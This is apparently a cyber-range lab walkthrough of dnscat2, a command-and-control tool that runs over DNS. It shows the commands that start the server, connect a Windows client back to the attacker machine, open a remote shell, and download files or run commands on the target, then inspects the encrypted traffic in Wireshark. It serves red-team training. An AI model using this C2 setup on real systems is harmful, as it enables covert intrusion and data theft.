## **INTRODUCTION**

**DNSCAT2** is a Command & Control tool that operates over DNS that allowing for stealthy operations. DNSCAT2 has a client and server file, the client is written in c language and the server in ruby language.

The client file is usually executed on the compromised machine or target. When executing the client you will mostly specify a domain name and all requests will be sent to the local DNS server, which are then redirected to the

authoritative DNS server for that domain (which you, presumably, have control of). If you don't have an authoritative DNS server, you can also use direct connections on UDP/53 (or whatever you choose).

They'll be faster, and still look like DNS traffic to the casual viewer, but it's much more obvious in a packet log (all domains are prefixed with "**dnscat.**"). This mode will frequently be blocked by firewalls.

The server is designed to be run on an **authoritative DNS server**. It's in ruby, and depends on several different gems. When you run it, much like the client, you specify which domain(s) it should listen for in addition to listening for

messages sent directly to it on UDP/53. When it receives traffic for one of those domains, it attempts to establish a logical connection. If it receives other traffic, it ignores it by default, but can also forward it upstream.

The project can be found on Github: **https://github.com/iagox86/dnscat2**

### **Features of Dnscat2**

- Encrypted Communication
    
- C2 Client & Server
    
- Support of multiple sessions
    
- Exfiltrates the information/files
    

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with the below listed VMs.

Browser-based access is provided via the web service for GUI and ssh service for web shell.

|**VM**|**IP**|**Username**|**Password**|
|---|---|---|---|
|Kali|192.168.125.100|kali|password|
|Workstation1|192.168.125.200|admin|p_assword7|

For VPN access steps see the Rules section.

## **DNSCAT2 USAGE**

First, we will start the server on the attacker's machine. Launch a terminal session on the kali machine and change to the following directory **/home/kali/Desktop/dnscat2/server.**

Let's run the below command to get the help options for the server:

```
ruby dnscat2.rb --help
```

It will output a list of help options to use when starting the server. The table below shows the information about the basic commands:

|Command|Description|Command Usage Examples|
|---|---|---|
|--help|gives help options|ruby dnscat2.rb --help|
|--version|gives the version of the tool|ruby dnscat2.rb --version|
|--dns|starts DNS server with host, port, and domain options|ruby dnscat2.rb --dns=host=192.168.125.100|
|domain|specifies domain which the server listens on|ruby dnscat2.rb --dns=domain=example.com|
|port|specifies the port for the server when it starts|ruby dnscat2.rb --dns=host=192.168.125.100,port=100|
|--security|sets the authentication to open or encrypted|ruby dnscat2.rb --dns=host=192.168.125.100 --security=open<br><br>ruby dnscat2.rb --dns=host=192.168.125.100 --security=encrypted|
|--packet-trace|display DNS packets|ruby dnscat2.rb --dns=host=192.168.125.100 --packet-trace|
|--secret|set a secret password to connect with the client|ruby dnscat2.rb --dns=host=192.168.125.100 --secret=12345|
|--cache|enables cache on the server, --no-cache means disabling cache|ruby dnscat2.rb --dns=host=192.168.125.100 --cache<br><br>ruby dnscat2.rb --dns=host=192.168.125.100 --no-cache|

### **RUNNING THE SERVER**

We should start the server first so type the command below:

```
ruby dnscat2.rb 
```

This is the simple command to start the DNS server by default on port 53 and on all interfaces. If you want you can add the **--dns=host** command to specify an IP for the server host and **port** to specify a port you want.

Output in the terminal will be shown like this:

![](https://cdn.cyberranges.com/public/user/6285ff56574e500007ccdfe2/410e7c70_dnscat2server.png)

You can also specify custom options when running the server. The server runs as an authoritative DNS server, therefore we can supply the domain it listens for.

```
ruby dnscat2.rb domain=test.com
```

In our lab, we are only using the IP to directly connect to the server.

### **RUNNING THE CLIENT AND GETTING A SESSION**

The client file is compiled to run on any system and is written in c. In this case, we will execute it on Windows and get a connection to our server. The file is located on the Desktop.

Open a PowerShell window on the provided VM and execute the client with the below command:

```
./dnscat2.exe --dns server=192.168.125.100,port=53 
```

![](https://cdn.cyberranges.com/public/user/6285ff56574e500007ccdfe2/5fc850c9_dnscat2client.png)

We are executing the dnscat client with the option **--dns=server** to specify the server, which is the Kali VM running the dnscat2 server.

Now we have a connection between the attacker and the victim machine. You can see that in the image below as it says: **New window created: 1**

Type **help** and wait for other information commands to be shown that are used only inside the connection.

![](https://cdn.cyberranges.com/public/user/6285ff56574e500007ccdfe2/6939699a_connection.png)

You should see now a list of help options on the screen. The table below shows information about the commands you can use after you make the connection without specifying a session:

|Command|Description|Command Usage Example|
|---|---|---|
|help|gives more options|help|
|echo|print what you want on the terminal|echo hello|
|kill|kill a session/window|kill 2|
|quit|exit from the dnscat server|quit|
|start|start another DNS server inside the connection|start --dns=host=ip-host|
|stop|stops a driver|stop 2|
|tunnels|shows the tunnels running|tunnels|
|set|set different global options|set secret=12345|
|windows|shows all the sessions/windows running|windows|
|window|interact with a session/window|window -i 1|

Before interacting with the new connection we should see how many sessions/windows we have in the connection.

Type `sessions` or `windows`

The output will show you how many sessions we have so we can see also the unique number of sessions we want to interact with it.

To interact with a session you should use the command:

```
session -i 1
```

You will see that the interaction is done. You can also use `window -i 1`, which is the same command as the session command that we have just used.

![](https://cdn.cyberranges.com/public/user/6285ff56574e500007ccdfe2/e4fcf7cb_interact.png)

After interacting with the opened session, we now have additional commands we can execute. Type **help** again to see other options since we have interacted with the windows machine.

The table below shows information about the commands you can use after you make the connection and after you have interacted with a session :

|Command|Description|Command Usage Example|
|---|---|---|
|help|gives more options|help|
|clear|clear the terminal|clear|
|delay|adds a delay for each request made|delay 2|
|echo|prints what you want on the terminal|echo hello|
|ping|send a ping to the remote host to make sure is still alive|ping|
|exec|execute a command to the target|exec notepad.exe|
|listen|listen to a port and send the connection to the other side|listen 8080 www.google.com:80|
|suspend|go back to the parent session|suspend|
|shutdown|shuts down the remote host|shutdown|
|download|download file from the other side|download /etc/hosts|
|upload|upload a file to the other side|upload /desktop/Examplescript.ps1 /Desktop|

Ping the host so you make sure it's alive and not dead.

```
ping
```

After this let's use the execute command. Try to execute the notepad as below:

```
exec notepad.exe
```

![](https://cdn.cyberranges.com/public/user/6285ff56574e500007ccdfe2/d3d70ef4_executenotepad.png)

Go now on the windows and you can see that the notepad is executed successfully.

![](https://cdn.cyberranges.com/public/user/6285ff56574e500007ccdfe2/2f9eaa51_notepadexecuted.png)

Sometimes it crashes the client so try to reconnect again on kali with command window -i 1 or whatever session is created.

We want now to open a shell and the command for that is very simple:

```
shell
```

A new window will be created as you see it on your screen and the image below also:

Interact with the shell now by typing the command `window -i` and the number of session created right now.

Now you can execute every system command. You can see from the image above that a new session is created and its number is 2.

![](https://cdn.cyberranges.com/public/user/6285ff56574e500007ccdfe2/2b5f7d0f_shellcreated.png)

You can see from the image above that the shell is opened (C:\Users\winadmin\Desktop) and it's not the dnscat2 terminal anymore.

Try the following commands below:

```
systeminfo
```

![](https://cdn.cyberranges.com/public/user/6285ff56574e500007ccdfe2/6f75149d_systeminfo.png)

Will give you system information and everything about it.

```
whoami
```

Will give the user name on the windows machine.

```
dir
```

It will list the contents of the directory.

```
ipconfig
```

Will give you the output of the network interfaces on the windows machine.

![](https://cdn.cyberranges.com/public/user/6285ff56574e500007ccdfe2/23541d1a_commands.png)

In some cases when running commands, the client might crash. Just execute the client again to get a new session.

### **INSPECTING TRAFFIC**

Since we know that the connection is encrypted, let's try to verify it with Wireshark.

Launch Wireshark on the Kali VM. Choose **eth0** interface. Let it capture traffic for about 20 seconds and then stop.

On the display filter field add the following filter as below:

```
ip.addr == 192.168.125.100 && dns
```

Type the protocol column, it will list every protocol that Wireshark has captured separated. Find the ones with DNS protocol as in the image below.

![](https://cdn.cyberranges.com/public/user/6285ff56574e500007ccdfe2/f2d17635_wireshark.png)

So if you can see from the image above, we cannot read any data that we have sent to the target windows machine. On the info column, you can see the domains start with the string **dnscat.** and a random number.

As explained in the intro section, all queries are prefixed with `dnscat.` since we didn't specify a domain for the server to listen for and connected directly via IP.

The connection between the two machines is **encrypted** and not readable by a third party.

## **CONCLUSION**

We have looked at using dnscat2 command and control functionality and its operation over DNS. Seeing as this is a tool that was developed a few years ago, whether it's a suitable C2 for modern operations and red team engagements is unlikely